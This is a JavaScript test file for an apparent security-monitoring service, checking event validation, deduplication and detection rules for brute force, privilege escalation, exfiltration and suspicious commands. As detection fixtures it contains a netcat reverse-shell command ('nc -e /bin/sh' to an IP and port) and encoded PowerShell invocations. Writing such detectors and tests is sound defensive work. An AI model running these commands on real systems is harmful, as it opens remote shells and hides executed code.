import test from 'node:test';
import assert from 'node:assert/strict';
import { createStore } from '../src/persistence/store.js';
import { validateAndNormalizeEvent, ValidationError } from '../src/ingestion/eventValidator.js';
import { ingestEvent } from '../src/ingestion/ingestionService.js';
import { analyzeEvent } from '../src/detection/threatEngine.js';
import { processSecurityEvent } from '../src/investigation/investigationPipeline.js';
import { loadConfig } from '../src/config/env.js';

test('CURRENT BEHAVIOUR: input validation rejects missing eventType, source, non-object payload, and invalid timestamp', () => {
  assert.throws(() => validateAndNormalizeEvent(null), (err) => err instanceof ValidationError && err.statusCode === 400);
  assert.throws(() => validateAndNormalizeEvent([]), ValidationError);
  assert.throws(() => validateAndNormalizeEvent({ source: 'fw' }), ValidationError);
  assert.throws(
    () => validateAndNormalizeEvent({ eventType: 'login', source: 'fw', timestamp: 'not-a-date' }),
    ValidationError
  );
});

test('CURRENT BEHAVIOUR: input validation rejects unrecognized severity/criticality/outcome and negative bytesOut', () => {
  assert.throws(
    () =>
      validateAndNormalizeEvent({
        eventType: 'NETWORK_FLOW',
        source: 'NetFlow',
        timestamp: '2026-05-01T10:00:00Z',
        severity: 'urgent',
        assetCriticality: 'tier0',
        outcome: 'blocked',
        bytesOut: -500
      }),
    (err) => err instanceof ValidationError && err.statusCode === 400 && err.details.length === 4
  );
});

test('CURRENT BEHAVIOUR: event normalization lowercases fields, defaults actor to unknown, and computes SHA-256 hashes', () => {
  const normalized = validateAndNormalizeEvent({
    eventType: ' Auth_Success ',
    source: ' Okta ',
    timestamp: '2026-05-01T10:00:00+00:00',
    sourceIp: ' 203.0.113.10 '
  });

  assert.equal(normalized.eventType, 'auth_success');
  assert.equal(normalized.source, 'okta');
  assert.equal(normalized.actor, 'unknown');
  assert.equal(normalized.sourceIp, '203.0.113.10');
  assert.equal(normalized.timestamp, '2026-05-01T10:00:00.000Z');
  assert.match(normalized.payloadHash, /^[a-f0-9]{64}$/);
  assert.match(normalized.fingerprint, /^[a-f0-9]{64}$/);
});

test('CURRENT BEHAVIOUR: security event ingestion stores event with UUID and records audit log', () => {
  const store = createStore({ filePath: null });
  const result = ingestEvent(
    { eventType: 'login', source: 'idp', timestamp: '2026-05-01T10:00:00Z', actor: 'alice' },
    store,
    { username: 'ingestor' }
  );

  assert.equal(result.status, 'ingested');
  assert.match(result.event.id, /^evt-/);
  assert.equal(result.event.ingestedBy, 'ingestor');
  assert.equal(store.listEvents().length, 1);
  assert.equal(store.listAuditLogs().length, 1);
  assert.equal(store.listAuditLogs()[0].action, 'event.ingested');
});

test('CURRENT BEHAVIOUR: duplicate event handling deduplicates by externalId/fingerprint without adding duplicate records', () => {
  const store = createStore({ filePath: null });
  const config = loadConfig({ dataFile: null });
  const raw = {
    externalId: 'ext-100',
    eventType: 'privilege_escalation',
    source: 'edr',
    timestamp: '2026-05-01T10:00:00Z',
    actor: 'bob'
  };

  const first = processSecurityEvent(raw, store, config);
  const second = processSecurityEvent(raw, store, config);

  assert.equal(first.status, 'ingested');
  assert.ok(first.incident);
  assert.equal(second.status, 'duplicate');
  assert.equal(second.event.id, first.event.id);
  assert.deepEqual(second.findings, []);
  assert.equal(second.incident, null);
  assert.equal(store.listEvents().length, 1);
});

test('CURRENT BEHAVIOUR: threat detection triggers RULE-002, RULE-003, RULE-004, and RULE-005 deterministically', () => {
  const store = createStore({ filePath: null });

  const privEsc = validateAndNormalizeEvent({
    eventType: 'privilege_escalation',
    source: 'edr',
    timestamp: '2026-05-01T10:00:00Z',
    actor: 'svc-app',
    assetCriticality: 'critical'
  });
  assert.ok(analyzeEvent(privEsc, store).some((f) => f.ruleId === 'RULE-002'));

  const exfil = validateAndNormalizeEvent({
    eventType: 'network_egress',
    source: 'proxy',
    timestamp: '2026-05-01T10:01:00Z',
    bytesOut: 15 * 1024 * 1024
  });
  assert.ok(analyzeEvent(exfil, store).some((f) => f.ruleId === 'RULE-003'));

  const cmd = validateAndNormalizeEvent({
    eventType: 'process_start',
    source: 'edr',
    timestamp: '2026-05-01T10:02:00Z',
    commandLine: 'powershell -enc SQBFAFgA'
  });
  assert.ok(analyzeEvent(cmd, store).some((f) => f.ruleId === 'RULE-004'));

  const critDenied = validateAndNormalizeEvent({
    eventType: 'db_query',
    source: 'db-audit',
    timestamp: '2026-05-01T10:03:00Z',
    assetCriticality: 'critical',
    outcome: 'denied'
  });
  assert.ok(analyzeEvent(critDenied, store).some((f) => f.ruleId === 'RULE-005'));
});

test('RULE-004 detects encoded PowerShell commands for both executable names and flag forms', () => {
  const store = createStore({ filePath: null });
  for (const executable of ['powershell', 'powershell.exe']) {
    for (const flag of ['-e', '-enc', '-EncodedCommand']) {
      const event = validateAndNormalizeEvent({
        eventType: 'process_start',
        source: 'edr',
        timestamp: '2026-05-01T10:04:00Z',
        commandLine: `${executable} ${flag} SQBFAFgA`
      });
      assert.ok(
        analyzeEvent(event, store).some((finding) => finding.ruleId === 'RULE-004'),
        `Expected RULE-004 for ${executable} ${flag}`
      );
    }
  }
});

test('RULE-004 does not mistake rsync -e for netcat while keeping nc -e detection', () => {
  const store = createStore({ filePath: null });
  const makeEvent = (commandLine) =>
    validateAndNormalizeEvent({
      eventType: 'process_start',
      source: 'edr',
      timestamp: '2026-05-01T10:05:00Z',
      commandLine
    });

  assert.equal(analyzeEvent(makeEvent('rsync -e "ssh -i key" /tmp/file host:/tmp/file'), store).some((f) => f.ruleId === 'RULE-004'), false);
  assert.equal(analyzeEvent(makeEvent('nc -e /bin/sh 203.0.113.8 4444'), store).some((f) => f.ruleId === 'RULE-004'), true);
});

test('CURRENT BEHAVIOUR: threat detection RULE-001 triggers on the 5th auth failure and links all 5 events to the incident', () => {
  const store = createStore({ filePath: null });
  const config = loadConfig({ dataFile: null });

  const results = [];
  for (let i = 1; i <= 5; i += 1) {
    results.push(
      processSecurityEvent(
        {
          eventType: 'auth_failure',
          source: 'vpn',
          timestamp: `2026-05-01T10:0${i}:00Z`,
          actor: 'alice',
          sourceIp: '198.51.100.99',
          outcome: 'failure',
          severity: 'low'
        },
        store,
        config
      )
    );
  }

  for (let i = 0; i < 4; i += 1) {
    assert.equal(results[i].findings.length, 0);
    assert.equal(results[i].incident, null);
  }

  const fifth = results[4];
  assert.equal(fifth.findings.length, 1);
  assert.equal(fifth.findings[0].ruleId, 'RULE-001');
  assert.ok(fifth.incident);
  assert.equal(fifth.incident.eventIds.length, 5);
  assert.ok(fifth.incident.eventIds.includes(fifth.event.id));
});

test('RULE-001 counts auth_failure events when outcome is omitted', () => {
  const store = createStore({ filePath: null });
  const config = loadConfig({ dataFile: null });
  const results = [];

  for (let i = 1; i <= 5; i += 1) {
    results.push(
      processSecurityEvent(
        {
          eventType: 'auth_failure',
          source: 'vpn',
          timestamp: `2026-05-01T11:0${i}:00Z`,
          actor: 'alice',
          sourceIp: '198.51.100.100'
        },
        store,
        config
      )
    );
  }

  assert.equal(results.slice(0, 4).some((result) => result.findings.some((finding) => finding.ruleId === 'RULE-001')), false);
  assert.ok(results[4].findings.some((finding) => finding.ruleId === 'RULE-001'));
});

